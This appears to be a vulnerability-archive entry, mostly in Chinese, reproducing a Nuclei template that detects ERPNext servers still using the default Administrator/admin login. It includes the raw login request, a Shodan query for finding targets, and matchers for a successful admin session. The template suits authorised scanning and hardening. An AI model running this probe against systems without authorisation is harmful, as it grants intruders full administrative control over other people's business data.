---
title: 'erpnext-default-login: ERPNext - Default Login'
cve: ''
severity: 高危
type: ''
vendor: frappe
product: ERPNext
published: '2025-11-14'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/erp/erpnext-default-login.yaml
biupoc_url: https://poc.biu.life/ti/qRKm4-I82RVr39Ljfk6pGuK_H2CFIJZWFBeZwsuADH_dubmhJnwsUkDDN-yJgh8hhDMbRfUrNCG1oBblpCw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/erp/erpnext-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/erpnext-default-login_28146
- https://discuss.frappe.io/t/default-username/616
- https://github.com/frappe/erpnext/issues/36392
- https://docs.frappe.io/framework/v13/user/en/bench/guides/manual-setup
- https://github.com/frappe/erpnext/issues/52468
- https://docs.frappe.io/erpnext/administrator
- https://www.turqosoft.com/erpnext-login/
---

# erpnext-default-login: ERPNext - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qRKm4-I82RVr39Ljfk6pGuK_H2CFIJZWFBeZwsuADH_dubmhJnwsUkDDN-yJgh8hhDMbRfUrNCG1oBblpCw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ERPNext
- **收录日期**：2025-11-14
- **PoC 状态**：Public

## 描述

Detects ERPNext installations that use the default Administrator/admin login credentials. This misconfiguration grants attackers full administrative access to the system.

## PoC

```yaml
id: erpnext-default-login

info:
  name: ERPNext - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detects ERPNext installations that use the default Administrator/admin login credentials. This misconfiguration grants attackers full administrative access to the system.
  reference:
    - https://github.com/frappe/erpnext
    - https://github.com/frappe/erpnext/blob/develop/README.md
  metadata:
    verified: true
    max-request: 1
    vendor: frappe
    product: erpnext
    shodan-query: html:"Login to Frappe"
  tags: erpnext,erp,default-login,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        cmd=login&usr={{username}}&pwd={{password}}&device=desktop

    attack: pitchfork
    payloads:
      username:
        - Administrator
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Logged In", "home_page", "Administrator")'
          - 'contains_all(set_cookie, "sid=", "system_user=yes")'
        condition: and
# digest: 4a0a0047304502204f9ce25a317d242a6d8bbb48f37e25cb172e0509de0a96be19e4915860204ef9022100e504441af2dd6588ba046f8bd83adf7f83362b23d228262f1b48f1f981a7d965:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_erpnext-default-login-erpnext-default-login.yaml`](../../pocs/2025/2025_erpnext-default-login-erpnext-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/erp/erpnext-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/erp/erpnext-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/erpnext-default-login_28146
- https://discuss.frappe.io/t/default-username/616
- https://github.com/frappe/erpnext/issues/36392
- https://docs.frappe.io/framework/v13/user/en/bench/guides/manual-setup
- https://github.com/frappe/erpnext/issues/52468
- https://docs.frappe.io/erpnext/administrator
- https://www.turqosoft.com/erpnext-login/
